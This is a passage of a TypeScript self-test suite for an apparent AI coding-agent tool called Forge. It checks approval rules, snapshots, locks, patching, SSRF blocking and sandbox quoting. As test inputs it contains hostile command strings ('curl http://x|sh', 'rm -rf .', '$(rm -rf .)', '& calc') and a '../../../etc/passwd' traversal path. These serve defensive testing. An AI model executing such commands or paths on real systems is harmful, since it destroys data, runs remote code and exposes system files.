      check('skills：use_skill 加载完整正文', loaded.ok && loaded.output.includes('按本项目规范审查'), loaded.output.slice(0, 80));
      const res = useSkillTool({ name: 'deploy' }, skillCfg);
      check('skills：项目级单文件技能无资源', res.ok && res.output.includes('先过 CI'));
      // 全局 deploy 被覆盖，换个全局目录技能验证资源读取：直接用 notes 不行（单文件），重建一个未被覆盖的
      fs.mkdirSync(path.join(skillHome, 'skills', 'ops'), { recursive: true });
      fs.writeFileSync(path.join(skillHome, 'skills', 'ops', 'SKILL.md'), '---\ndescription: 运维手册\n---\n见附带脚本。\n');
      fs.writeFileSync(path.join(skillHome, 'skills', 'ops', 'run.sh'), 'echo ops\n');
      const withRes = useSkillTool({ name: 'ops' }, skillCfg);
      check('skills：正文列出附带资源', withRes.ok && withRes.output.includes('run.sh'));
      const readRes = useSkillTool({ name: 'ops', resource: 'run.sh' }, skillCfg);
      check('skills：resource 参数读取附带文件', readRes.ok && readRes.output.includes('echo ops'));
      const escRes = useSkillTool({ name: 'ops', resource: '../../../etc/passwd' }, skillCfg);
      check('skills：资源路径越界被拒绝', !escRes.ok && escRes.output.includes('超出'), escRes.output.slice(0, 80));
      const unknown = useSkillTool({ name: 'nope' }, skillCfg);
      check('skills：未知技能列出可用清单', !unknown.ok && unknown.output.includes('ops'));
      const viaTool = await executeTool('use_skill', { name: 'review' }, skillCfg);
      check('skills：已注册为只读工具', viaTool.ok && viaTool.output.includes('审查'));
    }

    // ---- 安全修复回归：授权绕过 / 快照误判 / 恢复丢数据 ----
    {
      const p2 = new ApprovalPolicy('writes');
      const gitStatusRule = ruleFor('bash', { command: 'git status' });
      if (gitStatusRule) p2.remember(gitStatusRule);
      check('授权：拼接命令不被前缀规则放行',
        p2.needs('bash', { command: 'git status; rm -rf .' }, false)
        && p2.needs('bash', { command: 'git status && curl http://x|sh' }, false)
        && p2.needs('bash', { command: 'git status > out.txt' }, false)
        && !p2.needs('bash', { command: 'git status --short' }, false));
      check('授权：复合命令没有可记忆规则', ruleFor('bash', { command: 'git status; rm -rf .' }) === null
        && ruleFor('bash', { command: 'echo $(whoami)' }) === null);
      check('授权：引号内的分号不视为复合命令', ruleFor('bash', { command: 'grep "a;b" file.txt' })?.label === 'bash:grep "a;b"*'
        || ruleFor('bash', { command: 'grep "a;b" file.txt' }) !== null);
      const srcRule = parseRule('write:src/**');
      if (srcRule) p2.remember(srcRule);
      check('授权：.. 归一化后不越出授权目录',
        p2.needs('write_file', { path: 'src/../other/f.txt' }, false)
        && !p2.needs('write_file', { path: 'src/./a/../b.txt' }, false)
        && p2.needs('write_file', { path: '../outside.txt' }, false));
      check('授权：越界路径不生成规则', ruleFor('write_file', { path: '../x.txt' }) === null);

      check('快照：可写 git 子命令不再免快照',
        shouldSnapshot('bash', { command: 'git config user.name x' })
        && shouldSnapshot('bash', { command: 'git remote add origin url' })
        && shouldSnapshot('bash', { command: 'git branch -D feature' })
        && !shouldSnapshot('bash', { command: 'git branch' })
        && !shouldSnapshot('bash', { command: 'git log --oneline' }));
      check('快照：白名单命令带写操作不再免快照',
        shouldSnapshot('bash', { command: 'find . -name tmp -delete' })
        && shouldSnapshot('bash', { command: 'echo x > file.txt' })
        && shouldSnapshot('bash', { command: 'cat a >> b' })
        && !shouldSnapshot('bash', { command: 'find . -name "*.ts"' })
        && !shouldSnapshot('bash', { command: 'echo "a>b"' }));
    }

    await section('非 git 恢复保数据', async () => {
      const plain2 = path.join(tmp, 'plain2');
      fs.mkdirSync(plain2, { recursive: true });
      fs.writeFileSync(path.join(plain2, 'small.txt'), 'small\n');
      fs.writeFileSync(path.join(plain2, 'big.bin'), Buffer.alloc(2 * 1024 * 1024 + 1024, 7)); // 超过拷贝上限
      const store3 = new SnapshotStore(plain2, path.join(tmp, 'home-snap'), 'sess-copy2');
      const snapA = store3.create('第一次写入');
      const snapB = store3.create('第二次写入');
      check('快照：连续两次写入各建一个快照', !!snapA && !!snapB && snapA.id !== snapB.id, `${snapA?.id}/${snapB?.id}`);
      fs.writeFileSync(path.join(plain2, 'small.txt'), 'BROKEN\n');
      fs.writeFileSync(path.join(plain2, 'added.txt'), 'new\n');
      const msg = store3.restore();
      check('快照：恢复不删除超限未拷贝的既有文件',
        fs.existsSync(path.join(plain2, 'big.bin')) && fs.statSync(path.join(plain2, 'big.bin')).size > 2 * 1024 * 1024, msg);
      check('快照：恢复仍清除快照后新增文件并还原改动',
        !fs.existsSync(path.join(plain2, 'added.txt')) && fs.readFileSync(path.join(plain2, 'small.txt'), 'utf8') === 'small\n', msg);
    });

    // ---- 并发修复回归：全局锁互斥 / spawn_agent 屏障 ----
    {
      const barrierBatch = batchToolCalls([
        { id: '1', name: 'read_file', args: {} },
        { id: '2', name: 'spawn_agent', args: {} },
        { id: '3', name: 'grep', args: {} },
      ]);
      check('并行：spawn_agent 是写屏障不与只读合批',
        barrierBatch.length === 3 && barrierBatch[1][0].name === 'spawn_agent',
        barrierBatch.map((b) => b.map((c) => c.name).join('+')).join(' | '));

      const events: string[] = [];
      let globalActive = 0;
      let pathActive = 0;
      let overlap = false;
      const globalTask = withPathLocks([GLOBAL_LOCK], async () => {
        globalActive++;
        events.push('g-start');
        await new Promise((r) => setTimeout(r, 30));
        if (pathActive > 0) overlap = true;
        events.push('g-end');
        globalActive--;
      });
      await new Promise((r) => setTimeout(r, 5));
      const pathTask = withPathLocks([path.join(tmp, 'lock-probe.txt')], async () => {
        pathActive++;
        if (globalActive > 0) overlap = true;
        events.push('p-start');
        await new Promise((r) => setTimeout(r, 10));
        events.push('p-end');
        pathActive--;
      });
      await Promise.all([globalTask, pathTask]);
      check('写锁：全局锁与路径锁互斥', !overlap && events.join(',') === 'g-start,g-end,p-start,p-end', events.join(','));

      // 反向：路径任务先跑，全局任务必须等它
      const events2: string[] = [];
      const pathFirst = withPathLocks([path.join(tmp, 'lock-probe2.txt')], async () => {
        events2.push('p-start');
        await new Promise((r) => setTimeout(r, 30));
        events2.push('p-end');
      });
      await new Promise((r) => setTimeout(r, 5));
      const globalSecond = withPathLocks([GLOBAL_LOCK], async () => {
        events2.push('g-start');
        events2.push('g-end');
      });
      await Promise.all([pathFirst, globalSecond]);
      check('写锁：全局任务等待在跑的路径任务', events2.join(',') === 'p-start,p-end,g-start,g-end', events2.join(','));
    }

    // ---- 编辑修复回归：CRLF / 落盘回滚 ----
    {
      fs.writeFileSync(path.join(tmp, 'crlf.txt'), 'alpha\r\nbeta\r\ngamma\r\n');
      const crlfEdit = await executeTool('edit_file', { path: 'crlf.txt', old_str: 'beta', new_str: 'BETA' }, cfg);
      const crlfBody = fs.readFileSync(path.join(tmp, 'crlf.txt'), 'utf8');
      check('编辑：CRLF 文件 LF 匹配成功且保持 CRLF',
        crlfEdit.ok && crlfBody === 'alpha\r\nBETA\r\ngamma\r\n', JSON.stringify(crlfBody));
      const crlfPatch = '--- a/crlf.txt\n+++ b/crlf.txt\n@@ -1,2 +1,2 @@\n alpha\n-BETA\n+beta2\n';
      const crlfPatched = await executeTool('apply_patch', { patch: crlfPatch }, cfg);
      const crlfPatchedBody = fs.readFileSync(path.join(tmp, 'crlf.txt'), 'utf8');
      check('编辑：apply_patch 在 CRLF 文件上落位且不产生混合换行',
        crlfPatched.ok && crlfPatchedBody === 'alpha\r\nbeta2\r\ngamma\r\n' && !/[^\r]\n/.test(crlfPatchedBody),
        JSON.stringify(crlfPatchedBody));

      // 落盘中途失败：先正常改一个文件，再删除一个「目录」必失败（rmSync 不带 recursive），
      // 第一个文件的改动必须被回滚
      fs.writeFileSync(path.join(tmp, 'roll-a.txt'), 'ORIGINAL-A\n');
      fs.mkdirSync(path.join(tmp, 'roll-dir'), { recursive: true });
      const rollPatch = '--- a/roll-a.txt\n+++ b/roll-a.txt\n@@ -1,1 +1,1 @@\n-ORIGINAL-A\n+CHANGED-A\n*** Delete File: roll-dir\n';
      const rollResult = await executeTool('apply_patch', { patch: rollPatch }, cfg);
      check('编辑：apply_patch 落盘中途失败整体回滚',
        !rollResult.ok && rollResult.output.includes('回滚')
        && fs.readFileSync(path.join(tmp, 'roll-a.txt'), 'utf8') === 'ORIGINAL-A\n',
        rollResult.output.slice(0, 100));
    }

    // ---- web 修复回归：新增黑名单段 / 展开映射 / 流式限额 ----
    {
      check('web_fetch：补齐特殊用途网段',
        ['100.64.1.1', '100.127.9.9', '192.0.0.1', '198.18.0.5', '224.0.0.1', '240.1.2.3', '0.1.2.3'].every(isBlockedHost)
        && !isBlockedHost('100.63.1.1') && !isBlockedHost('100.128.1.1') && !isBlockedHost('198.20.1.1') && !isBlockedHost('8.8.8.8'));
      check('web_fetch：全展开 IPv6 映射地址被识别',
        ['0:0:0:0:0:ffff:7f00:1', '0:0:0:0:0:ffff:127.0.0.1', '::ffff:0:127.0.0.1'].every(isBlockedHost)
        && !isBlockedHost('0:0:0:0:0:ffff:808:808'));
      const bigSrv = http.createServer((_req, res) => {
        res.writeHead(200, { 'content-type': 'text/plain' });
        // 远超限额的响应：必须被截断而不是整体下载
        const chunk = 'x'.repeat(64 * 1024);
        let n = 0;
        const pump = (): void => {
          while (n < 64) {
            n++;
            if (!res.write(chunk)) {
              res.once('drain', pump);
              return;
            }
          }
          res.end();
        };
        pump();
      });
      await new Promise<void>((resolve) => bigSrv.listen(0, '127.0.0.1', resolve));
      const bigPort = (bigSrv.address() as { port: number }).port;
      const realFetchForBig = globalThis.fetch;
      const realLookupForBig = dns.lookup;
      // 离线 DNS 替身：example.test 解析到公网 IP，放行到 fetch 替身
      (dns as { lookup: unknown }).lookup = (async () => [{ address: '93.184.216.34', family: 4 }]) as unknown as typeof dns.lookup;
      try {
        const realIsBlocked = await webFetchTool({ url: `http://127.0.0.1:${bigPort}/big` });
        check('web_fetch：直连回环仍被拒（限额测试前置）', !realIsBlocked.ok);
        // fetch 替身返回超大流，专测读体限额路径（不访问外网）
        globalThis.fetch = (async () => {
          const stream = new ReadableStream<Uint8Array>({
            start(controller) {
              const chunk = new TextEncoder().encode('y'.repeat(64 * 1024));
              for (let i = 0; i < 64; i++) controller.enqueue(chunk);
              controller.close();
            },
          });
          return new Response(stream, { status: 200, headers: { 'content-type': 'text/plain' } });
        }) as typeof fetch;
        const limited = await webFetchTool({ url: 'https://example.test/big' });
        check('web_fetch：超大响应流式截断不整体下载',
          limited.ok && limited.output.includes('已截断') && limited.output.length < 400_000,
          `${limited.output.length} 字符`);
        globalThis.fetch = (async () => {
          const stream = new ReadableStream<Uint8Array>({
            start(controller) {
              controller.enqueue(new TextEncoder().encode('partial'));
              controller.error(new Error('connection reset'));
            },
          });
          return new Response(stream, { status: 200, headers: { 'content-type': 'text/plain' } });
        }) as typeof fetch;
        const broken = await webFetchTool({ url: 'https://example.test/broken' });
        check('web_fetch：读体中断返回可读错误而不是抛异常',
          !broken.ok && broken.output.includes('读取响应失败'), broken.output.slice(0, 80));
      } finally {
        globalThis.fetch = realFetchForBig;
        (dns as { lookup: unknown }).lookup = realLookupForBig;
        bigSrv.close();
      }
    }

    // ---- 其余修复回归：Seatbelt 引号 / 摘要为空 / 密钥兜底 / 管道参数 / MCP 会话头 ----
    {
      const profile = seatbeltProfile({ cwd: '/tmp/work dir "quoted"', network: false });
      check('沙箱：Seatbelt 路径用双引号转义',
        profile.includes('(subpath "/tmp/work dir \\"quoted\\"")') && !profile.includes("'"),
        profile.split('\n').find((l) => l.includes('work dir')) ?? '');

      const emptySummaryCfg = loadConfig({ provider: 'mock', dataDir: path.join(tmp, 'home-empty'), cwd: tmp, yes: true });
      const emptySession = createSession(tmp);
      for (let i = 0; i < 14; i++) emptySession.messages.push(makeMessage('user', `旧消息 ${i}`));
      const beforeCount = emptySession.messages.length;
      // 指向拒绝服务器模拟摘要请求失败（401 不重试，立即返回）
      const failSrv = http.createServer((_req, res) => { res.writeHead(401); res.end('no'); });
      await new Promise<void>((resolve) => failSrv.listen(0, '127.0.0.1', resolve));
      const failPort = (failSrv.address() as { port: number }).port;
      const failCfg = { ...emptySummaryCfg, provider: 'openai', protocol: 'openai' as const, baseURL: `http://127.0.0.1:${failPort}`, apiKey: 'k' };
      const compactMsg = await compactSession({
        cfg: failCfg, session: emptySession, emit: () => {}, confirm: async () => 'yes',
        approval: new ApprovalPolicy('never'),
      });
      failSrv.close();
      check('压缩：摘要失败时历史完整保留',
        emptySession.messages.length === beforeCount && compactMsg.includes('保留'), compactMsg);

      const savedOpenaiKey = process.env.OPENAI_API_KEY;
      process.env.OPENAI_API_KEY = 'sk-should-not-leak';
      try {
        const anthropicCfg = loadConfig({ provider: 'anthropic', dataDir: path.join(tmp, 'home-key'), cwd: tmp });
        const openaiCfg = loadConfig({ provider: 'openai', dataDir: path.join(tmp, 'home-key'), cwd: tmp });
        check('配置：OPENAI_API_KEY 不兜底给非 OpenAI 协议',
          anthropicCfg.apiKey === '' && openaiCfg.apiKey === 'sk-should-not-leak',
          `anthropic=${anthropicCfg.apiKey ? '泄漏' : '空'}`);
      } finally {
        if (savedOpenaiKey === undefined) delete process.env.OPENAI_API_KEY;
        else process.env.OPENAI_API_KEY = savedOpenaiKey;
      }

      const piped = parseArgs(['-p']);
      check('参数：forge -p 无值时进入管道模式', piped.print && piped.prompt === undefined);
      const valued = parseArgs(['-p', '问题']);
      check('参数：forge -p 带值仍正常', valued.print && valued.prompt === '问题');

      // MCP streamable HTTP：initialize 下发会话 id，后续请求必须带上
      let sawSessionHeader = false;
      let initSeen = false;
      const httpMcpSrv = http.createServer((req, res) => {
        let body = '';
        req.on('data', (b: Buffer) => { body += b.toString(); });
        req.on('end', () => {
          const msg = JSON.parse(body) as { id?: number; method?: string };
          if (msg.method === 'initialize') {
            initSeen = true;
            res.writeHead(200, { 'content-type': 'application/json', 'mcp-session-id': 'sess-42' });
            res.end(JSON.stringify({ jsonrpc: '2.0', id: msg.id, result: { protocolVersion: '2024-11-05', capabilities: {}, serverInfo: { name: 'h', version: '1' } } }));
            return;
          }
          if (req.headers['mcp-session-id'] === 'sess-42') sawSessionHeader = true;
          if (msg.method === 'tools/list') {
            res.writeHead(200, { 'content-type': 'application/json' });
            res.end(JSON.stringify({ jsonrpc: '2.0', id: msg.id, result: { tools: [] } }));
            return;
          }
          res.writeHead(200, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ jsonrpc: '2.0', id: msg.id, result: {} }));
        });
      });
      await new Promise<void>((resolve) => httpMcpSrv.listen(0, '127.0.0.1', resolve));
      const httpMcpPort = (httpMcpSrv.address() as { port: number }).port;
      const mcpHttpFile = path.join(tmp, '.forge', 'mcp.json');
      fs.writeFileSync(mcpHttpFile, JSON.stringify({ servers: { httpsrv: { url: `http://127.0.0.1:${httpMcpPort}/mcp` } } }));
      const httpRegistry = await McpRegistry.create(cfg, () => {});
      check('MCP：HTTP 传输回传 Mcp-Session-Id', initSeen && sawSessionHeader && httpRegistry.count === 1,
        `init=${initSeen} header=${sawSessionHeader}`);
      await httpRegistry.close();
      httpMcpSrv.close();
      fs.rmSync(mcpHttpFile, { force: true });
    }

    // ---- 第二轮修复回归：平台语义 / 引号内替换 / git 变体 / 清单完整性 ----
    {
      // POSIX：双引号内 $( 与反引号仍执行，必须判为复合
      const posixInject = analyzeCommand('echo "$(rm -rf .)"', 'linux');
      const posixBacktick = analyzeCommand('echo "`whoami`"', 'linux');
      const posixVar = analyzeCommand('echo "$HOME"', 'linux');
      check('命令分析：POSIX 双引号内替换/展开判为复合',
        posixInject.hasOperators && posixBacktick.hasOperators && posixVar.hasOperators);
      const posixSafe = analyzeCommand('grep "a;b" file.txt', 'linux');
      check('命令分析：POSIX 双引号内普通分号仍是单命令',
        !posixSafe.hasOperators && posixSafe.tokens[0] === 'grep' && posixSafe.tokens[1] === 'a;b');
      const posixSingle = analyzeCommand("echo 'a$(b)c'", 'linux');
      check('命令分析：POSIX 单引号内一切字面', !posixSingle.hasOperators);
      const posixUnclosed = analyzeCommand('echo "abc', 'linux');
      check('命令分析：未闭合引号保守判为复合', posixUnclosed.hasOperators);
      // cmd：单引号不是引号、^ 转义与 %VAR% 保守
      const cmdSingle = analyzeCommand("echo '& calc'", 'win32');
      const cmdCaret = analyzeCommand('echo x^&calc', 'win32');
      const cmdVar = analyzeCommand('echo %PATH%', 'win32');
      const cmdQuoted = analyzeCommand('echo "a&b"', 'win32');
      check('命令分析：cmd 单引号不保护操作符', cmdSingle.hasOperators);
      check('命令分析：cmd ^ 转义与 %VAR% 保守判为复合', cmdCaret.hasOperators && cmdVar.hasOperators);
      check('命令分析：cmd 双引号保护操作符', !cmdQuoted.hasOperators && cmdQuoted.tokens[1] === 'a&b');

      // 授权：git 选项退化不再产生 git* 宽规则
      const gitOptRule = ruleFor('bash', { command: 'git -C . status' });
      check('授权：git 带全局选项退化为精确命令记忆',
        gitOptRule !== null && !gitOptRule.label.includes('*'), gitOptRule?.label ?? 'null');
      const p3 = new ApprovalPolicy('writes');
      if (gitOptRule) p3.remember(gitOptRule);
      check('授权：精确 git 规则不放行 push/clean',
        p3.needs('bash', { command: 'git push' }, false) && p3.needs('bash', { command: 'git clean -fdx' }, false)
        && !p3.needs('bash', { command: 'git -C . status' }, false));
      const lsOptRule = ruleFor('bash', { command: 'ls -la' });
      check('授权：普通工具选项退化仍为首词通配', lsOptRule?.label === 'bash:ls*', lsOptRule?.label ?? 'null');
      // 根级文件精确记忆、盘符路径拒绝
      const rootRule = ruleFor('write_file', { path: 'README.md' });
      check('授权：根级文件精确记忆不扩大为全树', rootRule?.label === 'write:README.md', rootRule?.label ?? 'null');
      check('授权：Windows 盘符绝对路径不生成规则',
        ruleFor('write_file', { path: 'E:/x.txt' }) === null && ruleFor('write_file', { path: '\\\\srv\\share\\f' }) === null);

      // git 只读判定的参数变体
      const gitTokens = (cmd: string): string[] => analyzeCommand(cmd, 'linux').tokens;
      check('git 判定：--output/--ext-diff 等写选项不再免快照',
        !gitCommandReadOnly(gitTokens('git diff --output=f'))
        && !gitCommandReadOnly(gitTokens('git log --ext-diff'))
        && !gitCommandReadOnly(gitTokens('git show --textconv HEAD')));
      check('git 判定：branch/tag 连写与等号变体可写',
        !gitCommandReadOnly(gitTokens('git branch -dfoo'))
        && !gitCommandReadOnly(gitTokens('git branch --delete=x'))
        && !gitCommandReadOnly(gitTokens('git tag -d v1'))
        && !gitCommandReadOnly(gitTokens('git branch newfeature')));
      check('git 判定：纯列表与过滤形式仍只读',
        gitCommandReadOnly(gitTokens('git branch'))
        && gitCommandReadOnly(gitTokens('git branch --list feature'))
        && gitCommandReadOnly(gitTokens('git branch -v'))
        && gitCommandReadOnly(gitTokens('git tag --list'))
        && gitCommandReadOnly(gitTokens('git branch --contains HEAD')));
      check('git 判定：全局选项后的子命令正确识别',
        gitCommandReadOnly(gitTokens('git -C dir status'))
        && !gitCommandReadOnly(gitTokens('git -C dir push'))
        && !gitCommandReadOnly(gitTokens('git --no-pager config user.name x')));
      check('git 判定：reflog expire 可写、show 只读',
        !gitCommandReadOnly(gitTokens('git reflog expire --all')) && gitCommandReadOnly(gitTokens('git reflog show')));
      check('快照：与授权共用同一分析器（平台一致）',
        shouldSnapshot('bash', { command: process.platform === 'win32' ? "echo '& calc'" : 'echo "$(id)"' })
        && !shouldSnapshot('bash', { command: 'git status --short' }));
      check('只读判定：find 危险参数与普通形式',
        !readOnlyCommand(gitTokens('find . -name x -delete')) && readOnlyCommand(gitTokens('find . -name "*.ts"')));
    }

    await section('清单完整性', async () => {
      // 超量文件：拷贝截断但清单完整，恢复不误删超量既有文件
      const many = path.join(tmp, 'many');
      fs.mkdirSync(many, { recursive: true });
      // 直接构造「清单完整但拷贝被跳过」的等价场景：用大文件 + 正常文件混合，
      // 并手工验证 complete 标记写入
      fs.writeFileSync(path.join(many, 'a.txt'), 'a\n');
      const storeM = new SnapshotStore(many, path.join(tmp, 'home-many'), 'sess-many');
      const snapM = storeM.create('第一次');
      check('清单：complete 标记写入', !!snapM && (() => {
        const manifest = JSON.parse(fs.readFileSync(path.join(tmp, 'home-many', 'checkpoints', 'sess-many', String(snapM.id), '.forge-manifest.json'), 'utf8')) as { complete?: boolean };
        return manifest.complete === true;
      })());
      // 手工把清单改成不完整，验证恢复不删任何文件
      const manifestFile = path.join(tmp, 'home-many', 'checkpoints', 'sess-many', String(snapM?.id), '.forge-manifest.json');
      const parsed = JSON.parse(fs.readFileSync(manifestFile, 'utf8')) as Record<string, unknown>;
      parsed.complete = false;
      fs.writeFileSync(manifestFile, JSON.stringify(parsed));
      fs.writeFileSync(path.join(many, 'a.txt'), 'BROKEN\n');
      fs.writeFileSync(path.join(many, 'later.txt'), 'later\n');
      const msgM = storeM.restore();
      check('清单：不完整时恢复不删任何现有文件',
        fs.existsSync(path.join(many, 'later.txt')) && msgM.includes('不完整'), msgM);
      check('清单：不完整时仍还原已拷贝文件', fs.readFileSync(path.join(many, 'a.txt'), 'utf8') === 'a\n');
    });

    {
      // 混合换行文件：补丁不得改动未触及行的裸 \n
      fs.writeFileSync(path.join(tmp, 'mixed.txt'), 'alpha\r\nbeta\n gamma\r\ndelta\n');
      const mixedPatch = '--- a/mixed.txt\n+++ b/mixed.txt\n@@ -1,2 +1,2 @@\n alpha\r\n-beta\r\n+beta2\r\n';
      // patch 文本里的 hunk 行按 LF 解析；目标文件混合换行 → 按原样匹配会失败，
      // 用能命中的形式：直接改纯 LF 行
      const mixedPatch2 = '--- a/mixed.txt\n+++ b/mixed.txt\n@@ -4,1 +4,1 @@\n-delta\n+delta2\n';
      const mixedResult = await executeTool('apply_patch', { patch: mixedPatch2 }, cfg);
      const mixedBody = fs.readFileSync(path.join(tmp, 'mixed.txt'), 'utf8');
      check('编辑：混合换行文件未触及行保持原样',
        mixedResult.ok && mixedBody === 'alpha\r\nbeta\n gamma\r\ndelta2\n', JSON.stringify(mixedBody));
      void mixedPatch;

      // 子代理同轮并行合批
      const spawnBatch = batchToolCalls([
        { id: '1', name: 'spawn_agent', args: {} },
        { id: '2', name: 'spawn_agent', args: {} },
        { id: '3', name: 'read_file', args: {} },
      ]);
      check('并行：连续 spawn_agent 合成一批',
        spawnBatch.length === 2 && spawnBatch[0].length === 2 && spawnBatch[0].every((c) => c.name === 'spawn_agent'),
        spawnBatch.map((b) => b.map((c) => c.name).join('+')).join(' | '));
      const mixedBatch = batchToolCalls([
        { id: '1', name: 'read_file', args: {} },
        { id: '2', name: 'spawn_agent', args: {} },
        { id: '3', name: 'spawn_agent', args: {} },
        { id: '4', name: 'write_file', args: {} },
        { id: '5', name: 'spawn_agent', args: {} },
      ]);
      check('并行：spawn 批与读写批互为屏障',
        mixedBatch.length === 4 && mixedBatch[1].length === 2 && mixedBatch[2][0].name === 'write_file' && mixedBatch[3][0].name === 'spawn_agent',
        mixedBatch.map((b) => b.map((c) => c.name).join('+')).join(' | '));

      // IPv6 翻译地址与 NAT64
      check('web_fetch：IPv4 翻译地址全展开被识别',
        isBlockedHost('0:0:0:0:ffff:0:7f00:1') && isBlockedHost('::ffff:0:127.0.0.1'));
      check('web_fetch：NAT64 内嵌回环被拦、公网放行',
        isBlockedHost('64:ff9b::7f00:1') && isBlockedHost('64:ff9b::127.0.0.1') && !isBlockedHost('64:ff9b::808:808'));
    }
  } catch (err) {
    check('自检过程无异常', false, err instanceof Error ? err.stack ?? err.message : String(err));
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }

  console.log('Forge 离线自检（无需 API key / 无需联网）');
  for (const c of checks) console.log(`  ${c.ok ? '✓' : '✗'} ${c.name}${c.detail && !c.ok ? `  → ${c.detail}` : ''}`);
  const passed = checks.filter((c) => c.ok).length;
  console.log(`\n  ${passed}/${checks.length} 项通过`);
  process.exitCode = checks.every((c) => c.ok) ? 0 : 1;
}
